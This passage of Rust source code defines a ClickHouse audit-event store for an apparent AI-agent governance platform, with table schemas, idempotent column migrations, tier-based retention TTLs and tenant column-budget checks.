            .with_option("wait_for_async_insert", "1")
            .with_option("async_insert_deduplicate", "1");
        if let Some(u) = user {
            client = client.with_user(u);
        }
        if let Some(p) = password {
            client = client.with_password(p);
        }
        Self {
            client,
            database: database.to_string(),
            tenant_schema_store,
            agent_resolver,
            device_resolver,
            usage_emitter,
            tier_resolver,
        }
    }

    /// Create the `audit_events` table in ClickHouse if it does not already exist.
    ///
    /// Must be called once at startup (before any writes or queries).
    /// DDL is idempotent via `CREATE TABLE IF NOT EXISTS` — safe to call on every restart.
    ///
    /// Schema matches `crates/agentum-audit/clickhouse_schema.sql` exactly:
    /// - `ts DateTime` — 4-byte Unix timestamp (seconds); same wire format as
    ///   UInt32 but enables native TTL expressions and ClickHouse date
    ///   functions. NOTE: `ts` is both an ORDER BY key column *and* referenced
    ///   by the tier-aware TTL (TB1), so it cannot be widened to
    ///   `DateTime64(3)` at runtime — ClickHouse rejects `MODIFY COLUMN` on a
    ///   primary-key column (`ALTER_OF_COLUMN_IS_FORBIDDEN`) and a
    ///   `DateTime64`-typed TTL result (`BAD_TTL_EXPRESSION`). The 2106 cliff
    ///   widening (OPEN-38) needs an offline maintenance migration; see
    ///   `.claude/plan/issues/OPEN-38-clickhouse-ts-2106.md` "Deferred".
    /// - `ORDER BY (ts, agent_id)` — collocates per-agent events on disk; makes
    ///   per-agent time-range scans ~100× faster than a heap scan.
    /// - `LowCardinality` on low-cardinality columns — dictionary compression;
    ///   typical deployments have <30 distinct event_type/outcome/actor values.
    /// - `TTL ts + INTERVAL 365 DAY` — auto-expires rows; no cron needed.
    pub async fn ensure_schema(&self) -> Result<(), AgentumError> {
        // Add tenant_id to existing tables if it doesn't exist yet (idempotent).
        self.client
            .query("ALTER TABLE IF EXISTS audit_events ADD COLUMN IF NOT EXISTS tenant_id LowCardinality(String) DEFAULT ''")
            .execute()
            .await
            .ok(); // Ignore error — table may not exist yet (will be created below)

        // Add risk_score column to existing tables if missing (idempotent migration).
        self.client
            .query("ALTER TABLE IF EXISTS audit_events ADD COLUMN IF NOT EXISTS risk_score Float32 DEFAULT 0.0")
            .execute()
            .await
            .ok();

        // User identity + resource binding columns.
        // trace_id for distributed-trace correlation.
        for col in [
            "user_id String DEFAULT ''",
            "user_email String DEFAULT ''",
            "user_trust LowCardinality(String) DEFAULT ''",
            "resource_id String DEFAULT ''",
            "trace_id String DEFAULT ''",
        ] {
            self.client
                .query(&format!(
                    "ALTER TABLE IF EXISTS audit_events ADD COLUMN IF NOT EXISTS {col}"
                ))
                .execute()
                .await
                .ok();
        }

        // Create the primary audit events table.
        //
        // Schema notes:
        // - PARTITION BY toYYYYMM(ts): monthly partitions enable O(1) partition
        //   drops for data retention, and ClickHouse can skip entire months for
        //   time-range queries — critical for dashboard performance.
        // - ORDER BY (tenant_id, ts, agent_id, event_id): the FOUR-tuple is
        //   load-bearing.
        //     - `tenant_id` first → per-tenant scans are contiguous on disk.
        //     - `ts` second → time-range queries within a tenant are also
        //       contiguous (tens-of-millions-of-events dashboards stay fast).
        //     - `agent_id` third → per-agent time-range scans inherit the same
        //       locality, useful for "show me agent X's last hour".
        //     - `event_id` LAST → ReplacingMergeTree uses the ORDER BY tuple
        //       as the dedup key. Without `event_id` in the tuple, two
        //       distinct events emitted in the same second by the same agent
        //       in the same tenant would collapse into one during a merge —
        //       silent event loss. Including the unique `event_id` last
        //       preserves dedup correctness (DLQ-retry idempotency for the
        //       same UUID still works) while keeping time-locality at the
        //       prefix.
        //   Fixed from the previous `(tenant_id, event_id)`
        //   which was correct for dedup but pessimal for per-tenant time
        //   queries (no time-locality after the tenant prefix).
        //   NOTE: this is `CREATE TABLE IF NOT EXISTS`. Existing deployments
        //   keep their old ORDER BY until the table is re-created. Operators
        //   wanting the perf improvement on an existing deployment should
        //   schedule a migration: rename old → audit_events_v1, create fresh
        //   with new DDL, INSERT INTO audit_events SELECT * FROM
        //   audit_events_v1, then DROP audit_events_v1. (Reads remain safe
        //   throughout via the renamed table.)
        // - TTL ts + INTERVAL 365 DAY: auto-expires events after 365 days
        //   without manual cleanup crons; DELETE is handled as partition
        //   drop when possible.
        // - LowCardinality on columns with <100 distinct values (event_type,
        //   outcome, actor): dictionary compression + column encoding;
        //   typical event_type cardinality is ~25 so this gives ~4× storage
        //   savings.
        // - async_insert_deduplicate=1 (in client options) + unique event_id
        //   means DLQ retries that re-submit a batch are idempotent within
        //   the async insert window.
        // - ReplacingMergeTree provides durable deduplication beyond the
        //   async insert window: rows with the same ORDER BY tuple are
        //   collapsed during merges. This makes DLQ retries eventually-
        //   exactly-once rather than eventually-at-least-once. Note:
        //   duplicates may appear before a merge runs — use FINAL modifier
        //   or dedup_token if strict point-in-time dedup is needed.
        self.client
            .query(
                "CREATE TABLE IF NOT EXISTS audit_events (
                    event_id   String,
                    event_type LowCardinality(String),
                    ts         DateTime,
                    tenant_id  LowCardinality(String) DEFAULT '',
                    target_tenant_id LowCardinality(String) DEFAULT '',
                    agent_id   String,
                    session_id String,
                    actor      LowCardinality(String),
                    tool       String,
                    resource   String,
                    outcome    LowCardinality(String),
                    rule_id    Nullable(String),
                    risk_score Float32 DEFAULT 0.0,
                    detail     String,
                    user_id    String DEFAULT '',
                    user_email String DEFAULT '',
                    user_trust LowCardinality(String) DEFAULT '',
                    resource_id String DEFAULT '',
                    trace_id String DEFAULT '',
                    sequence_no   Nullable(UInt64),
                    log_timestamp Nullable(DateTime64(3, 'UTC')),
                    severity      Nullable(String),
                    classification Nullable(String),
                    source_ip     Nullable(String),
                    request_id    Nullable(String),
                    http_context  Nullable(String),
                    before_value  Nullable(String),
                    after_value   Nullable(String),
                    changed_fields Nullable(String),
                    operator_email Nullable(String),
                    operator_role  Nullable(String),
                    tags           Nullable(String),
                    policy_hash      String                 DEFAULT '',
                    advice           String                 DEFAULT '',
                    decision_source  LowCardinality(String) DEFAULT '',
                    operator_id      Nullable(String),
                    span_id          Nullable(String),
                    parent_span_id   Nullable(String),
                    risk_decomposition Nullable(String),
                    turn_id          Nullable(String),
                    latency_ms       Nullable(Int64),
                    prompt_tokens    Nullable(UInt64),
                    completion_tokens Nullable(UInt64),
                    cost_usd         Nullable(Float64)
                ) ENGINE = ReplacingMergeTree()
                PARTITION BY toYYYYMM(ts)
                ORDER BY (tenant_id, ts, agent_id, event_id)
                TTL ts + INTERVAL 365 DAY
                SETTINGS index_granularity = 8192",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Idempotent column additions for audit fields. Existing
        // tables created before these columns were added need ALTER TABLE.
        // trace_id for distributed-trace correlation.
        // sequence_no for sequence gap detection.
        for alter in [
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS user_id String DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS user_email String DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS user_trust LowCardinality(String) DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS resource_id String DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS trace_id String DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS sequence_no Nullable(UInt64)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS log_timestamp Nullable(DateTime64(3, 'UTC'))",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS severity Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS classification Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS source_ip Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS request_id Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS http_context Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS before_value Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS after_value Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS changed_fields Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS operator_email Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS operator_role Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS tags Nullable(String)",
            // Cedar decision-trace metadata. Non-null
            // with DEFAULT '' to match the merged `AuditEvent` Rust struct
            // (`policy_hash: String`, `decision_source: String` — see
            // `agentum-core/src/models/audit.rs` after the cedar-observability
            // merge). Post-ADR-0014 the `decision_source` value space is the
            // seven canonical plane IDs (`inproc`, `proxy`, …); legacy
            // central/local_pdp strings are normalized to `inproc` by the
            // mutation below. The `policy_hash` is the Cedar PolicySet hash
            // that the SDK/PDP also computes — same column.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS policy_hash String DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS advice String DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS decision_source LowCardinality(String) DEFAULT ''",
            // Canonical user dimension. `agent_user_id` is the
            // deterministic UUIDv5 derived from `(tenant, agent, canonical_user_id)`
            // and threaded onto every tool-call event so behavioral metrics
            // and the heatmap UI can group by stable user identity
            // across session expiration. Nullable to absorb historical rows
            // and emission sites that haven't been wired yet.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS agent_user_id Nullable(String)",
            // `target_tenant_id` for cross-tenant operator-action
            // attribution. `LowCardinality(String) DEFAULT ''` mirrors the
            // existing `tenant_id` shape; empty string means "same-tenant
            // action" (preserves index locality on the dominant traffic
            // pattern). Populated only when a SuperAdmin (or other
            // cross-tenant-capable operator) acts against another tenant.
            // Lives in the silent-`.ok()` batch for parity with the other
            // legacy audit-fields ALTERs — codec conflict on a static
            // column is operator-introduced drift worth tolerating for
            // restart idempotency.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS target_tenant_id LowCardinality(String) DEFAULT ''",
            // Close the silent-drop on `operator_id` /
            // `span_id` / `parent_span_id` / `risk_decomposition`. All four
            // existed on `AuditEvent` (with `#[serde(skip_serializing_if =
            // "Option::is_none")]`) but never reached the row struct; the
            // wire emit just left them off the INSERT body. Nullable
            // columns absorb older rows.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS operator_id Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS span_id Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS parent_span_id Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS risk_decomposition Nullable(String)",
            // Workspace/project scope columns. `Nullable(String)`
            // matches this table's existing `tenant_id String` convention
            // (UUIDs are stringified at the resolver boundary). `AFTER
            // tenant_id` keeps the on-disk column order intuitive for
            // operators inspecting via `DESCRIBE`. Historical rows
            // keep NULL; a one-shot backfill at
            // `scripts/ws14_backfill_audit_scope.sh` fills them.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS workspace_id Nullable(String) AFTER tenant_id",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS project_id Nullable(String) AFTER workspace_id",
            // Governing-revision attribution for forensic queries
            // ("which manifest revision produced this decision?"). Population
            // is the apply step's job; older rows keep NULL.
            // `governing_revision_id` is `Nullable(UUID)` because the
            // `clickhouse 0.11` crate's RowBinary serializer requires
            // `Option<T>` for any nullable column; `governing_revision_hash`
            // matches the same `Nullable(String)` shape as `policy_hash`'s
            // sibling fields above; `acl_resolver_resolved_at` is
            // `Nullable(DateTime64(6))` matching the existing audit
            // microsecond-precision convention.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS governing_revision_id Nullable(UUID)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS governing_revision_hash Nullable(String)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS acl_resolver_resolved_at Nullable(DateTime64(6))",
            // Split the cache-hit and HITL-grant semantics
            // off `decision_source` into dedicated columns. `hitl_grant_id`
            // is `Nullable(UUID)` (same shape as `governing_revision_id`
            // above — the `clickhouse 0.11` RowBinary serializer needs an
            // `Option<Uuid>` for any nullable UUID column). `cache_hit`
            // defaults to `false` so legacy rows persist unambiguously as
            // "not from cache".
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS hitl_grant_id Nullable(UUID)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS cache_hit Bool DEFAULT false",
            // Y06: fingerprint of the active PII hash/tokenize secret
            // at masking time. SHA-256(secret)[:16] = 16 hex chars (64 bits)
            // disambiguates rotation epochs without leaking the secret.
            // Nullable so legacy rows + no-PII rows persist as NULL.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS pii_key_id Nullable(String) DEFAULT NULL",
            // TB1 (GR-21): per-tenant tier stamp driving the per-tier
            // `MODIFY TTL` below. `LowCardinality(String) DEFAULT ''` mirrors
            // the `tenant_tier` column on `endpoint_audit_events`
            // (store.rs:6630). Rows whose tier the write path has not yet
            // stamped land as `''` and fall through to the 365-day table
            // default (see the TTL clause below) — the free/starter caps fire
            // only once the write path stamps the tier, exactly as the
            // endpoint plane does.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS tenant_tier LowCardinality(String) DEFAULT ''",
            // P1 (SUC-B2B2B-TIER-REWORK): the per-END-USER tier (distinct from
            // `tenant_tier` above, which is the billing tier of the tenant).
            // Agent-forwarded via `dimensions["user_tier"]` (also surfaced as a
            // `dim_user_tier` column by the dimension-materialiser); this
            // first-class column makes audit/alerts/dashboards filter by tier.
            // `LowCardinality(String) DEFAULT ''` — unstamped rows land as `''`.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS user_tier LowCardinality(String) DEFAULT ''",
            // GOVERNED-CAPABILITY-LIFECYCLE Phase 4 W14 — the canonical MCP
            // server id the event's tool-call targeted, denormalised so the MCP
            // drift/promote loop can `GROUP BY mcp_server_id` without JSON
            // extraction. `LowCardinality(String) DEFAULT ''` — non-MCP rows and
            // MCP rows with no derivable server_id land as `''`.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS mcp_server_id LowCardinality(String) DEFAULT ''",
            // Task 1.2 (risk-driven observability) — four signal-axis columns
            // consumed by `query_risk_aggregates`. All nullable so pre-existing
            // rows are absorbed without a backfill.
            //
            // `severity_band` — alert firing severity written by the alert
            //   firing pipeline (one of 'critical','high','medium','low').
            // `health_state`  — Shield health signal written by the endpoint
            //   plane (one of 'shield_broken','host_offline','shield_quiet').
            // `anomaly_kind`  — anomaly detector label (e.g. 'new_capability',
            //   'behavioral_drift').
            // `hitl_wait_seconds` — seconds a HITL approval request has been
            //   open at the time of the event (UInt32 for countIf range checks).
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS severity_band LowCardinality(String) DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS health_state LowCardinality(String) DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS anomaly_kind LowCardinality(String) DEFAULT ''",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS hitl_wait_seconds UInt32 DEFAULT 0",
            // eP1a — per-request governed-turn correlation id minted by the R22
            // proxy; joins the turn's audit rows (llm_call / llm_prompt_observed
            // / llm_end). Nullable so legacy rows + non-R22 emitters carry NULL.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS turn_id Nullable(String)",
            // eP1b — wall-clock latency (ms) of the governed turn, set by the
            // R22 proxy on the `llm_end` rows. `Nullable(Int64)` so legacy rows
            // + non-`llm_end` emitters carry NULL.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS latency_ms Nullable(Int64)",
            // eP1f — prompt/completion token counts parsed from the upstream
            // non-streaming `usage` block + a best-effort estimated USD cost,
            // set by the R22 proxy on the gated `llm_turn_observed` carrier.
            // `Nullable(UInt64)` for the counts (unsigned, within u64);
            // `Nullable(Float64)` for the cost (f64 — Float32 would round money).
            // Legacy rows + non-carrier emitters carry NULL.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS prompt_tokens Nullable(UInt64)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS completion_tokens Nullable(UInt64)",
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS cost_usd Nullable(Float64)",
            // F-14 — raw-emitted outcome preserved alongside the canonical
            // `outcome`. `DEFAULT outcome` backfills legacy rows to their own
            // (pre-canonical) outcome value so the column is never empty and the
            // would_block/observed/drift sub-distinction survives for forensics.
            // The historical canonicalization mutation (§4) reads outcome_raw
            // back, so this DEFAULT must land before that mutation runs.
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS outcome_raw LowCardinality(String) DEFAULT outcome",
        ] {
            // OPEN-12 (C): previously `.ok()` swallowed every ALTER error,
            // hiding genuine schema drift (codec conflict on a static column,
            // unsupported ALTER syntax against an older ClickHouse, a renamed
            // table). These columns all use `IF NOT EXISTS`, so an
            // already-applied ALTER returns `Ok` — the only failures that reach
            // this arm are real drift worth an operator's attention. We surface
            // them at `error!` but do NOT propagate: `ensure_schema` is the
            // restart-idempotency boundary, and a single column's ALTER failure
            // must not abort startup (the write path degrades to omitting that
            // column rather than the process refusing to boot).
            if let Err(e) = self.client.query(alter).execute().await {
                tracing::error!(
                    statement = alter,
                    error = %e,
                    "audit schema ALTER failed — possible drift; column may be missing on writes"
                );
                metrics::counter!("agentum_audit_schema_alter_failures_total").increment(1);
            }
        }

        // PASS2-CLEAN-01 (Item A): ADR-0014 decision_source vocabulary
        // unification. Legacy rows carry the pre-ADR central/local-pdp
        // strings; the live writer now only emits the seven canonical plane
        // IDs (the central Cedar engine emits `inproc`, with cache-hit
        // semantics moved to the dedicated `cache_hit` Bool column). Normalize
        // every legacy central/local-pdp value to `inproc` so dashboards see a
        // single vocabulary. ClickHouse `ALTER TABLE ... UPDATE` is an async
        // mutation; it is idempotent (the WHERE no longer matches once
        // applied) and runs after the `decision_source` column is guaranteed
        // present by the loop above. Surfaced-but-non-fatal, matching the
        // legacy ALTER loop.
        if let Err(e) = self
            .client
            .query(
                "ALTER TABLE audit_events UPDATE decision_source='inproc' \
                 WHERE decision_source IN ('central_evaluated','central_cache_hit',\
                 'central','local_pdp_evaluated','local_pdp_cache_hit','local_pdp','cache')",
            )
            .execute()
            .await
        {
            tracing::error!(
                error = %e,
                "audit decision_source vocabulary-normalize UPDATE failed — \
                 legacy central/local_pdp values may persist (ADR-0014)"
            );
            metrics::counter!("agentum_audit_schema_alter_failures_total").increment(1);
        }

        // OPEN-38 (GR-62) — PARTIAL: widen only `log_timestamp` to
        // `DateTime64(3, 'UTC')` (millisecond precision). `log_timestamp` is
        // neither an ORDER BY key column nor TTL-referenced, so the
        // `MODIFY COLUMN` is accepted on existing deployments and is
        // idempotent (no-op once already `DateTime64(3)`).
        //
        // `audit_events.ts` is DELIBERATELY NOT widened here: it is both an
        // ORDER BY primary-key column AND referenced by the tier-aware TTL
        // (TB1). ClickHouse rejects `MODIFY COLUMN ts DateTime64(3)` on both
        // counts — `ALTER_OF_COLUMN_IS_FORBIDDEN` (primary key) and, were the
        // TTL dropped first, `BAD_TTL_EXPRESSION` (a `DateTime64` TTL result
        // type is not allowed). Verified live against ClickHouse 24.10. The
        // 2106-cliff widening for `ts` requires an offline maintenance
        // migration (drop TTL → table rebuild → re-add TTL); deferred and
        // documented in `.claude/plan/issues/OPEN-38-clickhouse-ts-2106.md`.
        // The writer/reader keep `ts` as `u32` seconds to match the column.
        //
        // Surfaced-but-non-fatal, matching the legacy ALTER loop above.
        if let Err(e) = self
            .client
            .query("ALTER TABLE audit_events MODIFY COLUMN log_timestamp Nullable(DateTime64(3, 'UTC'))")
            .execute()
            .await
        {
            tracing::error!(
                error = %e,
                "audit log_timestamp widening ALTER failed — DateTime64(3) \
                 MODIFY COLUMN requires ClickHouse 22.8+; column may stay UInt32"
            );
            metrics::counter!("agentum_audit_schema_alter_failures_total").increment(1);
        }

        // TB1 (GR-21): per-tier TTL on `audit_events`, mirroring the
        // `endpoint_audit_events` pattern (store.rs:6691). Applied as a
        // separate `MODIFY TTL` step (not in the CREATE TABLE DDL) so
        // existing tables pick it up on a forward-only run. ClickHouse
        // evaluates the WHERE clause at merge time. The tier vocabulary
        // matches `agentum-core::tier_limits` (free=30d, starter=90d,
        // pro/enterprise=365d). Rows with `tenant_tier = ''` (write path
        // hasn't stamped a tier yet) fall into the 365-day branch — a
        // misconfigured/untiered row is never auto-deleted early, matching
        // the safety stance of the endpoint TTL. `ts` is a plain
        // `DateTime` so no `toDateTime()` wrap is needed (unlike the
        // endpoint table's `DateTime64(6)` `occurred_at`).
        //
        // PilotUnlimited does not need a per-tier expression here: the
        // 365-day table-level default applies uniformly and pilots manage
        // their own retention (the license-mode interlock lives at the
        // quota gates, not in this DDL — TB1).
        self.client
            .query(
                "ALTER TABLE audit_events MODIFY TTL \
                    ts + INTERVAL 30  DAY DELETE WHERE tenant_tier = 'free', \
                    ts + INTERVAL 90  DAY DELETE WHERE tenant_tier = 'starter', \
                    ts + INTERVAL 365 DAY DELETE WHERE tenant_tier IN ('pro', 'enterprise', '')",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Emit the per-tenant `dim_*` columns + the `dim_overflow`
        // map. These steps deliberately propagate errors (`?` rather than
        // `.ok()`) so codec-conflict and invalid-column failures surface
        // to the operator + to the transactional install path. The
        // existing legacy `.ok()` adds above are unchanged.
        self.ensure_overflow_column().await?;
        self.apply_all_agent_schemas().await?;

        // Y07 — diagnostic redaction-health table. The server-side
        // sampler (1% by default, per-tenant override) re-runs the
        // canonical DLP patterns over the pre-sanitize detail of
        // ingested audit events and records one row per match. Operators
        // use this to detect systemic SDK-side masking misses.
        //
        // `sample_token` carries a masked token (`"<8-hex>/<len>c"`), NOT
        // the raw matched substring (OPEN-07, `pii.md` rule 7). It is
        // collision-resistant for triage correlation and contains no
        // recoverable PII.
        //
        // TTL 30 days auto-purges; cardinality is bounded by the sample
        // rate. ORDER BY (tenant_id, ts, agent_id) mirrors the
        // `audit_events` locality so per-tenant time-range dashboards
        // stay fast.
        self.client
            .query(
                "CREATE TABLE IF NOT EXISTS pii_health_findings (
                    finding_id UUID DEFAULT generateUUIDv4(),
                    ts DateTime DEFAULT now(),
                    tenant_id String,
                    agent_id String,
                    event_id String,
                    pattern_id String,
                    field_path String,
                    sample_token String,
                    severity LowCardinality(String),
                    sdk_pii_key_id Nullable(String),
                    INDEX pattern_id_idx pattern_id TYPE set(0) GRANULARITY 1
                ) ENGINE = MergeTree()
                ORDER BY (tenant_id, ts, agent_id)
                TTL ts + INTERVAL 30 DAY DELETE",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // OPEN-07 — migrate existing deployments that still carry the raw
        // `sample` column to the masked `sample_token` column. Idempotent:
        // on fresh installs the `sample` column never existed and the
        // `RENAME COLUMN IF EXISTS` is a no-op. The `let _ =` swallows the
        // error on ClickHouse versions before 22.4 that lack the
        // `IF EXISTS` clause — the table is already created with
        // `sample_token` above, so startup proceeds either way.
        let _ = self
            .client
            .query(
                "ALTER TABLE pii_health_findings \
                 RENAME COLUMN IF EXISTS sample TO sample_token",
            )
            .execute()
            .await;

        // OPEN-38 (GR-62): `pii_health_findings.ts` is NOT widened to
        // `DateTime64(3)` here — like `audit_events.ts` it is both an ORDER BY
        // primary-key column and TTL-referenced (`TTL ts + INTERVAL 30 DAY`),
        // so ClickHouse rejects the runtime `MODIFY COLUMN`. The 2106-cliff
        // widening is deferred to an offline maintenance migration; see
        // `.claude/plan/issues/OPEN-38-clickhouse-ts-2106.md` "Deferred". The
        // `PiiHealthFindingWire.ts` wire field stays `u32` seconds to match.

        Ok(())
    }

    /// `dim_overflow Map(LowCardinality(String), String)` carries
    /// dimension values for schemas above the 24-materialised cap and
    /// any extra unknown-but-declared dimensions. Idempotent.
    async fn ensure_overflow_column(&self) -> Result<(), AgentumError> {
        self.exec_alter(
            "ALTER TABLE audit_events ADD COLUMN IF NOT EXISTS \
             dim_overflow Map(LowCardinality(String), String) DEFAULT map()",
        )
        .await
    }

    /// Walk every live tenant schema and apply its materialised
    /// `dim_*` columns. Trusts the DB: rows in `tenant_schemas` were
    /// validated on insert (the install path calls `AgentSchema::parse_value`),
    /// so this path uses `serde_json::from_value` without re-running
    /// the validator.
    async fn apply_all_agent_schemas(&self) -> Result<(), AgentumError> {
        let schemas = self
            .tenant_schema_store
            .list_all_live()
            .await
            .map_err(|e| AgentumError::Config(format!("tenant_schema list: {e}")))?;
        for stored in schemas {
            let schema: AgentSchema = serde_json::from_value(stored.definition)
                .map_err(|e| AgentumError::Config(format!("tenant_schema decode: {e}")))?;
            self.apply_agent_schema(&schema)
                .await
                .map_err(|e| AgentumError::Config(format!("schema apply: {e}")))?;
        }
        Ok(())
    }

    /// Public entry point used by the schema-install
    /// transaction. Applies the `dim_*` columns from `schema` and
    /// returns a [`SchemaApplyReport`] enumerating the ones added.
    ///
    /// "ADD COLUMN IF NOT EXISTS" is metadata-only and idempotent at the
    /// ClickHouse layer. Codec is honoured only on the first ADD — a
    /// later attempt with a different codec on an existing column is a
    /// no-op at the CH layer, so we detect that case by probing
    /// `system.columns` first and surface a [`SchemaApplyError::CodecConflict`].
    ///
    /// Errors propagate up the caller chain (the install path returns 4xx);
    /// no silent skips.
    pub async fn apply_agent_schema(
        &self,
        schema: &AgentSchema,
    ) -> Result<SchemaApplyReport, SchemaApplyError> {
        apply_agent_schema_inner(self, schema).await
    }

    /// **Deprecated.** Renamed to [`Self::apply_agent_schema`];
    /// retained for one cycle.
    #[deprecated(note = "Renamed to apply_agent_schema per PRE-S2-08")]
    pub async fn apply_tenant_schema(
        &self,
        schema: &AgentSchema,
    ) -> Result<SchemaApplyReport, SchemaApplyError> {
        self.apply_agent_schema(schema).await
    }

    /// Assert the tenant-wide ClickHouse materialised column
    /// budget will stay under [`TENANT_COLUMN_BUDGET_CAP`] (64) if
    /// `candidate_dims` is installed on `agent_id`.
    ///
    /// The check walks every live `agent_schemas` row for `tenant_id`,
    /// collects the union of declared dimension names (skipping any
    /// row whose `agent_id == ignoring_agent_id` so re-installing the
    /// same agent's schema isn't double-counted), then unions in the
    /// `candidate_dims` and returns `AgentumError::TenantColumnBudgetExceeded`
    /// if the result exceeds the cap. The install handler maps that
    /// error to `409 Conflict` with body
    /// `{"error": "tenant_column_budget_exceeded", ...}`.
    ///
    /// Per-agent cap (24) is enforced at parse time;
    /// this method enforces the tenant-wide aggregate.
    pub async fn assert_tenant_column_budget_under_cap(
        &self,
        tenant_id: Uuid,
        candidate_dims: &[&str],
        ignoring_agent_id: Option<Uuid>,
    ) -> Result<(), AgentumError> {
        let live = self
            .tenant_schema_store
            .list_live_for_tenant(tenant_id)
            .await
            .map_err(|e| AgentumError::Config(format!("tenant_schema list: {e}")))?;

        let mut union: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
        for stored in live {
            if let Some(ignore) = ignoring_agent_id {
                if stored.agent_id == ignore {
                    continue;
                }
            }
            let schema: AgentSchema = match serde_json::from_value(stored.definition) {
                Ok(s) => s,
                Err(e) => {
                    return Err(AgentumError::Config(format!(
                        "agent_schema decode (tenant={tenant_id} agent={agent}): {e}",
                        agent = stored.agent_id
                    )));
                }
            };
            for d in &schema.dimensions {
                union.insert(d.name.clone());
            }
        }
        for c in candidate_dims {
            union.insert((*c).to_string());
        }

        let total = union.len();
        if total > TENANT_COLUMN_BUDGET_CAP {
            return Err(AgentumError::TenantColumnBudgetExceeded {
                cap: TENANT_COLUMN_BUDGET_CAP,
                total,
                tenant_id,
            });
        }
        Ok(())
    }

    // `DroppedDim` is defined at module level (see below). It pairs the
    // dim's logical name (the `dim_overflow` map key) with an optional
    // ClickHouse column (set only for materialized dims). Inherent on
    // `ClickHouseAuditStore` so callers don't need to import the type
    // separately.

    /// Probe whether any of `dropped_dims` has at least one
    /// row with non-empty data within the last `window_days`. Returns
    /// one `(logical_name, days_since_last_seen)` per hit; empty Vec =
    /// clean. Stops at the first hit because
    /// `AgentumError::DataLossNotAllowed` is single-dim per error.
    ///
    /// Each `DroppedDim` carries both the **logical** dim name (the
    /// `dimensions[].name` field — used as the `dim_overflow` map key)
    /// and an optional ClickHouse **column** name (set when the dim was
    /// materialized; `None` for overflow-only dims). The probe checks
    /// **both** locations:
    ///
    /// 1. The materialized `dim_<column>` column when present — same SQL
    ///    pattern as `distinct_scope_values` at `store.rs:3541-3547`.
    /// 2. The `dim_overflow Map(LowCardinality(String), String)` column,
    ///    keyed by the logical name. The `mapContains` predicate is
    ///    O(map-size) per row but the per-row map is tiny (≤ a few keys
    ///    in steady state) so the cost is dominated by the `tenant_id +
    ///    ts` index scan that bounds the rows scanned.
    ///
    /// ## ClickHouse subtleties
    ///
    /// - Uses `notEmpty(...)` rather than `IS NOT NULL`. The
    ///   `LowCardinality(String)` default is `''` (empty string), not
    ///   NULL — an `IS NOT NULL` predicate would match every historical
    ///   row and block every install. Same trap on the overflow side:
    ///   `dim_overflow['absent']` returns `''`, not NULL, so we check
    ///   `mapContains` AND `notEmpty(dim_overflow[...])` together.
    /// - Column names are sanitised through `validate_column_name`
    ///   before format-interpolation. Logical names are bound through
    ///   the `?` parameter mechanism — never interpolated.
    /// - Two queries per dim (one materialized, one overflow) when both
    ///   apply; the first hit wins. Total query count is bounded by
    ///   `2 * dropped_dims.len()`; install is not a hot path.
    pub async fn probe_dropped_dims_have_data(
        &self,
        tenant_id: Uuid,
        dropped_dims: &[DroppedDim],
        window_days: u32,
    ) -> Result<Vec<(String, u32)>, AgentumError> {
        if dropped_dims.is_empty() {
